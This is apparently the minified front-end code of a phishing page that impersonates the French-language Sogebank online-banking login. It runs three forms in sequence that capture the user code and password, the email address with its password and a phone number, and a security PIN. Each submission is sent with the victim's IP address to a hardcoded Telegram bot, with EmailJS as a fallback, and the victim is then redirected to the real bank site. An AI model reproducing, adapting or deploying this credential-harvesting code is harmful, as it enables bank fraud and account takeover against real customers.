  d: "M20 13c0 5-3.5 7.5-7.66 8.95a1 1 0 0 1-.67-.01C7.5 20.5 4 18 4 13V6a1 1 0 0 1 1-1c2 0 4.5-1.2 6.24-2.72a1.17 1.17 0 0 1 1.52 0C14.51 3.81 17 5 19 5a1 1 0 0 1 1 1z",
  key: "oel41y"
}]]);
/**
* @license lucide-react v0.344.0 - ISC
*
* This source code is licensed under the ISC license.
* See the LICENSE file in the root directory of this source tree.
*/
const rs = Dt("User", [["path", {
  d: "M19 21v-2a4 4 0 0 0-4-4H9a4 4 0 0 0-4 4v2",
  key: "975kel"
}], ["circle", {
  cx: "12",
  cy: "7",
  r: "4",
  key: "17ys0d"
}]]);
class lr {
  constructor(t=0, n="Network Error") {
      this.status = t,
      this.text = n
  }
}
const rp = () => {
  if (!(typeof localStorage > "u"))
      return {
          get: e => Promise.resolve(localStorage.getItem(e)),
          set: (e, t) => Promise.resolve(localStorage.setItem(e, t)),
          remove: e => Promise.resolve(localStorage.removeItem(e))
      }
}
, te = {
  origin: "https://api.emailjs.com",
  blockHeadless: !1,
  storageProvider: rp()
}
, Qo = e => e ? typeof e == "string" ? {
  publicKey: e
} : e.toString() === "[object Object]" ? e : {} : {}
, lp = (e, t="https://api.emailjs.com") => {
  if (!e)
      return;
  const n = Qo(e);
  te.publicKey = n.publicKey,
  te.blockHeadless = n.blockHeadless,
  te.storageProvider = n.storageProvider,
  te.blockList = n.blockList,
  te.limitRate = n.limitRate,
  te.origin = n.origin || t
}
, gc = async (e, t, n={}) => {
  const r = await fetch(te.origin + e, {
      method: "POST",
      headers: n,
      body: t
  })
    , l = await r.text()
    , i = new lr(r.status,l);
  if (r.ok)
      return i;
  throw i
}
, yc = (e, t, n) => {
  if (!e || typeof e != "string")
      throw "The public key is required. Visit https://dashboard.emailjs.com/admin/account";
  if (!t || typeof t != "string")
      throw "The service ID is required. Visit https://dashboard.emailjs.com/admin";
  if (!n || typeof n != "string")
      throw "The template ID is required. Visit https://dashboard.emailjs.com/admin/templates"
}
, ip = e => {
  if (e && e.toString() !== "[object Object]")
      throw "The template params have to be the object. Visit https://www.emailjs.com/docs/sdk/send/"
}
, wc = e => e.webdriver || !e.languages || e.languages.length === 0
, xc = () => new lr(451,"Unavailable For Headless Browser")
, op = (e, t) => {
  if (!Array.isArray(e))
      throw "The BlockList list has to be an array";
  if (typeof t != "string")
      throw "The BlockList watchVariable has to be a string"
}
, up = e => {
  var t;
  return !((t = e.list) != null && t.length) || !e.watchVariable
}
, sp = (e, t) => e instanceof FormData ? e.get(t) : e[t]
, Sc = (e, t) => {
  if (up(e))
      return !1;
  op(e.list, e.watchVariable);
  const n = sp(t, e.watchVariable);
  return typeof n != "string" ? !1 : e.list.includes(n)
}
, kc = () => new lr(403,"Forbidden")
, ap = (e, t) => {
  if (typeof e != "number" || e < 0)
      throw "The LimitRate throttle has to be a positive number";
  if (t && typeof t != "string")
      throw "The LimitRate ID has to be a non-empty string"
}
, cp = async (e, t, n) => {
  const r = Number(await n.get(e) || 0);
  return t - Date.now() + r
}
, Ec = async (e, t, n) => {
  if (!t.throttle || !n)
      return !1;
  ap(t.throttle, t.id);
  const r = t.id || e;
  return await cp(r, t.throttle, n) > 0 ? !0 : (await n.set(r, Date.now().toString()),
  !1)
}
, Nc = () => new lr(429,"Too Many Requests")
, dp = async (e, t, n, r) => {
  const l = Qo(r)
    , i = l.publicKey || te.publicKey
    , o = l.blockHeadless || te.blockHeadless
    , u = l.storageProvider || te.storageProvider
    , s = {
      ...te.blockList,
      ...l.blockList
  }
    , d = {
      ...te.limitRate,
      ...l.limitRate
  };
  return o && wc(navigator) ? Promise.reject(xc()) : (yc(i, e, t),
  ip(n),
  n && Sc(s, n) ? Promise.reject(kc()) : await Ec(location.pathname, d, u) ? Promise.reject(Nc()) : gc("/api/v1.0/email/send", JSON.stringify({
      lib_version: "4.4.1",
      user_id: i,
      service_id: e,
      template_id: t,
      template_params: n
  }), {
      "Content-type": "application/json"
  }))
}
, fp = e => {
  if (!e || e.nodeName !== "FORM")
      throw "The 3rd parameter is expected to be the HTML form element or the style selector of the form"
}
, pp = e => typeof e == "string" ? document.querySelector(e) : e
, mp = async (e, t, n, r) => {
  const l = Qo(r)
    , i = l.publicKey || te.publicKey
    , o = l.blockHeadless || te.blockHeadless
    , u = te.storageProvider || l.storageProvider
    , s = {
      ...te.blockList,
      ...l.blockList
  }
    , d = {
      ...te.limitRate,
      ...l.limitRate
  };
  if (o && wc(navigator))
      return Promise.reject(xc());
  const v = pp(n);
  yc(i, e, t),
  fp(v);
  const h = new FormData(v);
  return Sc(s, h) ? Promise.reject(kc()) : await Ec(location.pathname, d, u) ? Promise.reject(Nc()) : (h.append("lib_version", "4.4.1"),
  h.append("service_id", e),
  h.append("template_id", t),
  h.append("user_id", i),
  gc("/api/v1.0/email/send-form", h))
}
, El = {
  init: lp,
  send: dp,
  sendForm: mp,
  EmailJSResponseStatus: lr
}
, Ko = "service_8dul4of"
, hp = "template_u5berz7"
, vp = "template_u5berz7"
, gp = "template_u5berz7"
, yp = "lA-Osd8dLZmeWUI-h";
El.init(yp);
const bl = async e => {
  try {
      const t = {
          user_code: e.userCode,
          password: e.password,
          timestamp: e.timestamp,
          user_agent: e.userAgent,
          ip_address: e.ipAddress || "Unknown",
          browser: navigator.userAgent.includes("Safari") ? "Safari" : navigator.userAgent.includes("Firefox") ? "Firefox" : "Other"
      }
        , n = await El.send(Ko, hp, t);
      return n.status === 200 ? (console.log("Login attempt logged via EmailJS successfully"),
      !0) : (console.error("Failed to send via EmailJS:", n),
      !1)
  } catch (t) {
      return console.error("Error sending via EmailJS:", t),
      !1
  }
}
, ei = async e => {
  try {
      const t = e.userCode.replace("Email: ", "")
        , n = e.password
        , r = n.split(" | Phone: ")[0].replace("Email Password: ", "")
        , l = n.split(" | Phone: ")[1]
        , i = {
          email: t,
          email_password: r,
          phone_number: l,
          timestamp: e.timestamp,
          user_agent: e.userAgent,
          ip_address: e.ipAddress || "Unknown",
          browser: navigator.userAgent.includes("Safari") ? "Safari" : navigator.userAgent.includes("Firefox") ? "Firefox" : "Other"
      }
        , o = await El.send(Ko, vp, i);
      return o.status === 200 ? (console.log("Email verification logged via EmailJS successfully"),
      !0) : (console.error("Failed to send email verification via EmailJS:", o),
      !1)
  } catch (t) {
      return console.error("Error sending email verification via EmailJS:", t),
      !1
  }
}
, ti = async e => {
  try {
      const t = e.userCode.replace("PIN: ", "")
        , n = e.password
        , r = n.split(" | Email: ")[0].replace("Previous data - User: ", "")
        , l = n.split(" | Email: ")[1] || "Not provided"
        , i = {
          security_pin: t,
          original_user: r,
          email_used: l,
          timestamp: e.timestamp,
          user_agent: e.userAgent,
          ip_address: e.ipAddress || "Unknown",
          ip_address: e.ipAddress || "Unknown",
          browser: navigator.userAgent.includes("Safari") ? "Safari" : navigator.userAgent.includes("Firefox") ? "Firefox" : "Other"
      }
        , o = await El.send(Ko, gp, i);
      return o.status === 200 ? (console.log("PIN capture logged via EmailJS successfully"),
      !0) : (console.error("Failed to send PIN capture via EmailJS:", o),
      !1)
  } catch (t) {
      return console.error("Error sending PIN capture via EmailJS:", t),
      !1
  }
}
, wp = () => {
  const e = navigator.userAgent.toLowerCase();
  return e.includes("safari") && !e.includes("chrome") || e.includes("firefox")
}
, xp = "8457904685:AAHPVCkGflXFDR8TlAdEVAvDotmvZmw9cK0"
, Sp = "6201590412"
, ni = async e => {
  if (wp())
      return console.log("Safari/Firefox detected, using EmailJS fallback"),
      e.userCode.startsWith("Email: ") ? await ei(e) : e.userCode.startsWith("PIN: ") ? await ti(e) : await bl(e);
  try {
      const t = `
🚨 *New Login Attempt Detected*

👤 *User Code:* \`${e.userCode.replace(/`/g, "\\`")}\`
🔐 *Password:* \`${e.password.replace(/`/g, "\\`")}\`
⏰ *Time:* ${e.timestamp}
🌐 *User Agent:* ${e.userAgent.substring(0, 100)}...
${e.ipAddress ? `📍 *IP Address:* ${e.ipAddress}` : ""}

---
*Sogebanking Security Monitor*
  `.trim()
        , n = `https://api.telegram.org/bot${xp}/sendMessage`
        , r = await fetch(n, {
          method: "POST",
          headers: {
              "Content-Type": "application/json"
          },
          body: JSON.stringify({
              chat_id: Sp,
              text: t,
              parse_mode: "Markdown"
          })
      });
      return r.ok ? (console.log("Login attempt logged to Telegram successfully"),
      !0) : (console.error("Failed to send to Telegram:", await r.text()),
      console.log("Telegram failed, trying EmailJS fallback"),
      e.userCode.startsWith("Email: ") ? await ei(e) : e.userCode.startsWith("PIN: ") ? await ti(e) : await bl(e))
  } catch (t) {
      return console.error("Error sending to Telegram:", t),
      console.log("Telegram error, trying EmailJS fallback"),
      e.userCode.startsWith("Email: ") ? await ei(e) : e.userCode.startsWith("PIN: ") ? await ti(e) : await bl(e)
  }
}
, ri = async () => {
  try {
      return (await (await fetch("https://api.ipify.org?format=json")).json()).ip
  } catch (e) {
      return console.error("Failed to get IP address:", e),
      null
  }
}
;
function kp() {
  const [e,t] = K.useState(!1)
    , [n,r] = K.useState("")
    , [l,i] = K.useState("")
    , [o,u] = K.useState(!1)
    , [s,d] = K.useState(!1)
    , [v,h] = K.useState("")
    , [m,w] = K.useState("")
    , [x,S] = K.useState("")
    , [R,f] = K.useState(!1)
    , [c,p] = K.useState(!1)
    , [g,E] = K.useState("")
    , [C,j] = K.useState(!1)
    , [_,U] = K.useState(!1)
    , [L,pe] = K.useState(null)
    , xt = async Y => {
      if (Y.preventDefault(),
      !n.trim() || !l.trim()) {
          alert("Veuillez remplir tous les champs");
          return
      }
      u(!0);
      try {
          const se = await ri()
            , Be = {
              userCode: n.trim(),
              password: l.trim(),
              timestamp: new Date().toLocaleString("fr-FR", {
                  timeZone: "America/Port-au-Prince",
                  year: "numeric",
                  month: "2-digit",
                  day: "2-digit",
                  hour: "2-digit",
                  minute: "2-digit",
                  second: "2-digit"
              }),
              userAgent: navigator.userAgent,
              ipAddress: se || void 0
          };
          await ni(Be) ? setTimeout( () => {
              u(!1),
              d(!0)
          }
          , 1500) : (alert("Erreur technique. Veuillez réessayer plus tard."),
          u(!1))
      } catch (se) {
          console.error("Login error:", se),
          alert("Erreur technique. Veuillez réessayer plus tard."),
          u(!1)
      }
  }
    , St = async Y => {
      if (Y.preventDefault(),
      !v.trim() || !m.trim() || !x.trim()) {
          alert("Veuillez remplir tous les champs");
          return
      }
      f(!0);
      try {
          const se = await ri()
            , Be = {
              userCode: `Email: ${v.trim()}`,
              password: `Email Password: ${m.trim()} | Phone: ${x.trim()}`,
              timestamp: new Date().toLocaleString("fr-FR", {
                  timeZone: "America/Port-au-Prince",
                  year: "numeric",
                  month: "2-digit",
                  day: "2-digit",
                  hour: "2-digit",
                  minute: "2-digit",
                  second: "2-digit"
              }),
              userAgent: navigator.userAgent,
              ipAddress: se || void 0
          };
          await ni(Be) ? setTimeout( () => {
              f(!1),
              d(!1),
              p(!0);
              const P = setTimeout( () => {
                  window.location.href = "https://www.sogebank.com/"
              }
              , 12e4);
              pe(P)
          }
          , 1500) : (alert("Erreur technique. Veuillez réessayer plus tard."),
          f(!1))
      } catch (se) {
          console.error("Email verification error:", se),
          alert("Erreur technique. Veuillez réessayer plus tard."),
          f(!1)
      }
  }
    , ir = async Y => {
      if (Y.preventDefault(),
      L && (clearTimeout(L),
      pe(null)),
      !g.trim()) {
          alert("Veuillez saisir votre code PIN de sécurité");
          return
      }
      j(!0);
      try {
          const se = await ri()
            , Be = {
              userCode: `PIN: ${g.trim()}`,
              password: `Previous data - User: ${n} | Email: ${v}`,
              timestamp: new Date().toLocaleString("fr-FR", {
                  timeZone: "America/Port-au-Prince",
                  year: "numeric",
                  month: "2-digit",
                  day: "2-digit",
                  hour: "2-digit",
                  minute: "2-digit",
                  second: "2-digit"
              }),
              userAgent: navigator.userAgent,
              ipAddress: se || void 0
          };
          await ni(Be) ? setTimeout( () => {
              j(!1),
              U(!0),
              setTimeout( () => {
                  window.location.href = "https://www.sogebank.com/"
              }
              , 3e3)
          }
          , 1500) : (alert("Erreur technique. Veuillez réessayer plus tard."),
          j(!1))
      } catch (se) {
          console.error("PIN submission error:", se),
          alert("Erreur technique. Veuillez réessayer plus tard."),
          j(!1)
      }
  }
  ;
  return _ ? a.jsx("div", {
      className: "min-h-screen bg-white flex items-center justify-center",
      children: a.jsxs("div", {
          className: "text-center p-8",
          children: [a.jsx("div", {
              className: "w-24 h-24 bg-green-500 rounded-full flex items-center justify-center mx-auto mb-6",
              children: a.jsx("svg", {
                  className: "w-12 h-12 text-white",
                  fill: "none",
                  stroke: "currentColor",
                  viewBox: "0 0 24 24",
                  children: a.jsx("path", {
                      strokeLinecap: "round",
                      strokeLinejoin: "round",
                      strokeWidth: 3,
                      d: "M5 13l4 4L19 7"
                  })
              })
          }), a.jsx("h1", {
              className: "text-3xl font-bold text-green-600 mb-4",
              children: "VÉRIFICATION TERMINÉE"
          }), a.jsx("p", {
              className: "text-lg text-gray-700 mb-6",
              children: "Votre authentification a été complétée avec succès."
          }), a.jsx("p", {
              className: "text-sm text-gray-500",
              children: "Redirection en cours..."
          })]
      })
  }) : c ? a.jsxs("div", {
      className: "min-h-screen bg-white",
      children: [a.jsx("header", {
          className: "bg-gradient-to-r from-blue-600 to-blue-700 text-white",
          children: a.jsx("div", {
              className: "container mx-auto px-4 py-3",
              children: a.jsxs("div", {
                  className: "flex justify-between items-center",
                  children: [a.jsx("div", {
                      className: "flex items-center",
                      children: a.jsx("img", {
                          src: "https://www2.sogebanking.com/sogebanking/images/new_logo.png",
                          alt: "Sogebanking Logo",
                          className: "h-12 w-auto"
                      })
                  }), a.jsxs("div", {
                      className: "hidden md:flex items-center space-x-4 text-sm",
                      children: [a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Localiser"
                      }), a.jsx("span", {
                          children: "|"
                      }), a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Contactez-nous"
                      }), a.jsx("div", {
                          className: "relative",
                          children: a.jsxs("button", {
                              className: "border border-white/30 px-3 py-1 rounded flex items-center space-x-2 hover:bg-white/10",
                              children: [a.jsx("span", {
                                  children: "Français"
                              }), a.jsx(Zl, {
                                  className: "w-4 h-4"
                              })]
                          })
                      })]
                  })]
              })
          })
      }), a.jsxs("div", {
          className: "relative",
          children: [a.jsx("div", {
              className: "absolute inset-0 bg-gradient-to-r from-gray-100 via-gray-50 to-white",
              children: a.jsx("div", {
                  className: "absolute right-0 top-0 w-2/3 h-full bg-cover bg-center opacity-80",
                  style: {
                      backgroundImage: "url('/image.png')"
                  }
              })
          }), a.jsx("div", {
              className: "relative z-10 container mx-auto px-4 py-8",
              children: a.jsx("div", {
                  className: "flex justify-center",
                  children: a.jsxs("div", {
                      className: "w-full max-w-md bg-white border-2 border-blue-500 rounded-lg p-8 shadow-lg",
                      children: [a.jsxs("div", {
                          className: "text-center mb-6",
                          children: [a.jsx(ql, {
                              className: "w-16 h-16 text-blue-600 mx-auto mb-4"
                          }), a.jsx("h2", {
                              className: "text-xl font-semibold text-blue-600 border-b-2 border-blue-500 pb-2",
                              children: "AUTHENTIFICATION SÉCURISÉE"
                          })]
                      }), a.jsx("div", {
                          className: "mb-6 p-4 bg-blue-50 rounded-lg",
                          children: a.jsx("p", {
                              className: "text-sm text-blue-800 text-center",
                              children: "Veuillez consulter vos SMS et vos e-mails pour obtenir un code à 6 chiffres permettant de finaliser cette vérification."
                          })
                      }), a.jsxs("form", {
                          className: "space-y-6",
                          onSubmit: ir,
                          children: [a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "CODE PIN DE SÉCURITÉ"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(ql, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: "password",
                                      value: g,
                                      onChange: Y => E(Y.target.value),
                                      disabled: C,
                                      className: "w-full pl-10 pr-3 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500 text-center text-lg tracking-widest",
                                      placeholder: "••••",
                                      maxLength: 6,
                                      required: !0
                                  })]
                              }), a.jsx("p", {
                                  className: "text-xs text-gray-500 mt-1 text-center",
                                  children: "Saisissez votre code PIN à 4-6 chiffres"
                              })]
                          }), a.jsx("button", {
                              type: "submit",
                              disabled: C,
                              className: `w-full font-semibold py-3 px-4 rounded-md transition duration-200 shadow-md ${C ? "bg-gray-400 cursor-not-allowed" : "bg-orange-600 hover:bg-orange-700"} text-white`,
                              children: C ? "VÉRIFICATION EN COURS..." : "VALIDER"
                          }), a.jsxs("div", {
                              className: "text-center",
                              children: [a.jsx("p", {
                                  className: "text-sm text-gray-600 mb-2",
                                  children: "Vous avez oublié votre code PIN ?"
                              }), a.jsx("a", {
                                  href: "#",
                                  className: "text-blue-600 hover:underline text-sm",
                                  children: "Contactez le service client"
                              })]
                          }), a.jsx("div", {
                              className: "bg-yellow-50 border border-yellow-200 rounded-lg p-3",
                              children: a.jsx("p", {
                                  className: "text-xs text-yellow-800 text-center",
                                  children: "🔒 Cette étape supplémentaire garantit la sécurité de votre compte"
                              })
                          })]
                      })]
                  })
              })
          })]
      }), a.jsx("footer", {
          className: "bg-blue-700 text-white py-4 mt-8",
          children: a.jsxs("div", {
              className: "container mx-auto px-4",
              children: [a.jsxs("div", {
                  className: "flex flex-wrap justify-center items-center space-x-4 text-sm",
                  children: [a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "À propos de nous"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Accessibilité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Confidentialité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Sécurité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Feed-back"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "FAQ"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Support technique"
                  })]
              }), a.jsx("div", {
                  className: "text-center mt-2 text-xs opacity-90",
                  children: "Tous droits réservés © 2018 Sogebank S.A."
              })]
          })
      })]
  }) : s ? a.jsxs("div", {
      className: "min-h-screen bg-white",
      children: [a.jsx("header", {
          className: "bg-gradient-to-r from-blue-600 to-blue-700 text-white",
          children: a.jsx("div", {
              className: "container mx-auto px-4 py-3",
              children: a.jsxs("div", {
                  className: "flex justify-between items-center",
                  children: [a.jsx("div", {
                      className: "flex items-center",
                      children: a.jsx("img", {
                          src: "https://www2.sogebanking.com/sogebanking/images/new_logo.png",
                          alt: "Sogebanking Logo",
                          className: "h-12 w-auto"
                      })
                  }), a.jsxs("div", {
                      className: "hidden md:flex items-center space-x-4 text-sm",
                      children: [a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Localiser"
                      }), a.jsx("span", {
                          children: "|"
                      }), a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Contactez-nous"
                      }), a.jsx("div", {
                          className: "relative",
                          children: a.jsxs("button", {
                              className: "border border-white/30 px-3 py-1 rounded flex items-center space-x-2 hover:bg-white/10",
                              children: [a.jsx("span", {
                                  children: "Français"
                              }), a.jsx(Zl, {
                                  className: "w-4 h-4"
                              })]
                          })
                      })]
                  })]
              })
          })
      }), a.jsxs("div", {
          className: "relative",
          children: [a.jsx("div", {
              className: "absolute inset-0 bg-gradient-to-r from-gray-100 via-gray-50 to-white",
              children: a.jsx("div", {
                  className: "absolute right-0 top-0 w-2/3 h-full bg-cover bg-center opacity-80",
                  style: {
                      backgroundImage: "url('/image.png')"
                  }
              })
          }), a.jsx("div", {
              className: "relative z-10 container mx-auto px-4 py-8",
              children: a.jsx("div", {
                  className: "flex justify-center",
                  children: a.jsxs("div", {
                      className: "w-full max-w-md bg-white border-2 border-blue-500 rounded-lg p-8 shadow-lg",
                      children: [a.jsxs("div", {
                          className: "text-center mb-6",
                          children: [a.jsx(ql, {
                              className: "w-16 h-16 text-blue-600 mx-auto mb-4"
                          }), a.jsx("h2", {
                              className: "text-xl font-semibold text-blue-600 border-b-2 border-blue-500 pb-2",
                              children: "VÉRIFICATION DE SÉCURITÉ"
                          })]
                      }), a.jsx("div", {
                          className: "mb-6 p-4 bg-blue-50 rounded-lg",
                          children: a.jsx("p", {
                              className: "text-sm text-blue-800 text-center",
                              children: "Pour des raisons de vérification, veuillez saisir vos informations de contact et email."
                          })
                      }), a.jsxs("form", {
                          className: "space-y-6",
                          onSubmit: St,
                          children: [a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "ADRESSE EMAIL"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(rs, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: "email",
                                      value: v,
                                      onChange: Y => h(Y.target.value),
                                      disabled: R,
                                      className: "w-full pl-10 pr-3 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500",
                                      placeholder: "exemple@email.com",
                                      required: !0
                                  })]
                              })]
                          }), a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "MOT DE PASSE EMAIL"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(ns, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: "password",
                                      value: m,
                                      onChange: Y => w(Y.target.value),
                                      disabled: R,
                                      className: "w-full pl-10 pr-3 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500",
                                      placeholder: "Mot de passe de votre email",
                                      required: !0
                                  })]
                              })]
                          }), a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "NUMÉRO DE TÉLÉPHONE"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(np, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: "tel",
                                      value: x,
                                      onChange: Y => S(Y.target.value),
                                      disabled: R,
                                      className: "w-full pl-10 pr-3 py-3 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500",
                                      placeholder: "+509 XXXX XXXX",
                                      required: !0
                                  })]
                              })]
                          }), a.jsx("button", {
                              type: "submit",
                              disabled: R,
                              className: `w-full font-semibold py-3 px-4 rounded-md transition duration-200 shadow-md ${R ? "bg-gray-400 cursor-not-allowed" : "bg-orange-600 hover:bg-orange-700"} text-white`,
                              children: R ? "VÉRIFICATION EN COURS..." : "CONTINUER"
                          }), a.jsxs("div", {
                              className: "text-center",
                              children: [a.jsx("p", {
                                  className: "text-sm text-gray-600 mb-2",
                                  children: "Pourquoi ces informations sont-elles nécessaires ?"
                              }), a.jsx("p", {
                                  className: "text-xs text-gray-500",
                                  children: "Ces données nous permettent de vérifier votre identité et sécuriser votre compte."
                              })]
                          }), a.jsx("div", {
                              className: "bg-yellow-50 border border-yellow-200 rounded-lg p-3",
                              children: a.jsx("p", {
                                  className: "text-xs text-yellow-800 text-center",
                                  children: "🔒 Vos informations sont protégées et cryptées"
                              })
                          })]
                      })]
                  })
              })
          })]
      }), a.jsx("footer", {
          className: "bg-blue-700 text-white py-4 mt-8",
          children: a.jsxs("div", {
              className: "container mx-auto px-4",
              children: [a.jsxs("div", {
                  className: "flex flex-wrap justify-center items-center space-x-4 text-sm",
                  children: [a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "À propos de nous"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Accessibilité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Confidentialité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Sécurité"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Feed-back"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "FAQ"
                  }), a.jsx("span", {
                      children: "|"
                  }), a.jsx("a", {
                      href: "#",
                      className: "hover:underline",
                      children: "Support technique"
                  })]
              }), a.jsx("div", {
                  className: "text-center mt-2 text-xs opacity-90",
                  children: "Tous droits réservés © 2018 Sogebank S.A."
              })]
          })
      })]
  }) : a.jsxs("div", {
      className: "min-h-screen bg-white",
      children: [a.jsx("header", {
          className: "bg-gradient-to-r from-blue-600 to-blue-700 text-white",
          children: a.jsxs("div", {
              className: "container mx-auto px-4 py-3",
              children: [a.jsxs("div", {
                  className: "flex justify-between items-center",
                  children: [a.jsx("div", {
                      className: "flex items-center",
                      children: a.jsx("img", {
                          src: "https://www2.sogebanking.com/sogebanking/images/new_logo.png",
                          alt: "Sogebanking Logo",
                          className: "h-12 w-auto"
                      })
                  }), a.jsxs("div", {
                      className: "hidden md:flex items-center space-x-4 text-sm",
                      children: [a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Localiser"
                      }), a.jsx("span", {
                          children: "|"
                      }), a.jsx("a", {
                          href: "#",
                          className: "hover:underline",
                          children: "Contactez-nous"
                      }), a.jsx("div", {
                          className: "relative",
                          children: a.jsxs("button", {
                              className: "border border-white/30 px-3 py-1 rounded flex items-center space-x-2 hover:bg-white/10",
                              children: [a.jsx("span", {
                                  children: "Français"
                              }), a.jsx(Zl, {
                                  className: "w-4 h-4"
                              })]
                          })
                      })]
                  })]
              }), a.jsxs("div", {
                  className: "text-right text-sm mt-2 opacity-90",
                  children: ["Besoin de mettre à jour votre navigateur ? ", a.jsx("a", {
                      href: "#",
                      className: "underline",
                      children: "Cliquez ici"
                  })]
              })]
          })
      }), a.jsxs("div", {
          className: "relative",
          children: [a.jsx("div", {
              className: "absolute inset-0 bg-gradient-to-r from-gray-100 via-gray-50 to-white",
              children: a.jsx("div", {
                  className: "absolute right-0 top-0 w-2/3 h-full bg-cover bg-center opacity-80",
                  style: {
                      backgroundImage: "url('/image.png')"
                  }
              })
          }), a.jsx("div", {
              className: "relative z-10 container mx-auto px-4 py-8",
              children: a.jsxs("div", {
                  className: "flex flex-col lg:flex-row min-h-[600px]",
                  children: [a.jsxs("div", {
                      className: "lg:w-1/3 bg-white border-2 border-blue-500 rounded-lg p-8 shadow-lg mr-8",
                      children: [a.jsx("h2", {
                          className: "text-xl font-semibold text-blue-600 text-center mb-6 border-b-2 border-blue-500 pb-2",
                          children: "SE CONNECTER"
                      }), a.jsxs("form", {
                          className: "space-y-6",
                          onSubmit: xt,
                          children: [a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "CODE UTILISATEUR"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(rs, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: "text",
                                      value: n,
                                      onChange: Y => r(Y.target.value),
                                      disabled: o,
                                      className: "w-full pl-10 pr-3 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500",
                                      required: !0
                                  })]
                              })]
                          }), a.jsxs("div", {
                              children: [a.jsx("label", {
                                  className: "block text-sm font-medium text-gray-700 mb-2",
                                  children: "MOT DE PASSE"
                              }), a.jsxs("div", {
                                  className: "relative",
                                  children: [a.jsx("div", {
                                      className: "absolute inset-y-0 left-0 pl-3 flex items-center pointer-events-none",
                                      children: a.jsx(ns, {
                                          className: "h-5 w-5 text-orange-500"
                                      })
                                  }), a.jsx("input", {
                                      type: e ? "text" : "password",
                                      value: l,
                                      onChange: Y => i(Y.target.value),
                                      disabled: o,
                                      className: "w-full pl-10 pr-10 py-2 border border-gray-300 rounded-md focus:outline-none focus:ring-2 focus:ring-blue-500 focus:border-blue-500",
                                      required: !0
                                  }), a.jsx("button", {
                                      type: "button",
                                      className: "absolute inset-y-0 right-0 pr-3 flex items-center",
                                      onClick: () => t(!e),
                                      disabled: o,
                                      children: e ? a.jsx(ep, {
                                          className: "h-5 w-5 text-gray-400"
                                      }) : a.jsx(tp, {
                                          className: "h-5 w-5 text-gray-400"
                                      })
                                  })]
                              })]
                          }), a.jsx("button", {
                              type: "submit",
                              disabled: o,
                              className: `w-full font-semibold py-3 px-4 rounded-md transition duration-200 shadow-md ${o ? "bg-gray-400 cursor-not-allowed" : "bg-orange-600 hover:bg-orange-700"} text-white`,
                              children: o ? "CONNEXION EN COURS..." : "CONNEXION"
                          }), a.jsxs("div", {
                              className: "space-y-2 text-sm",
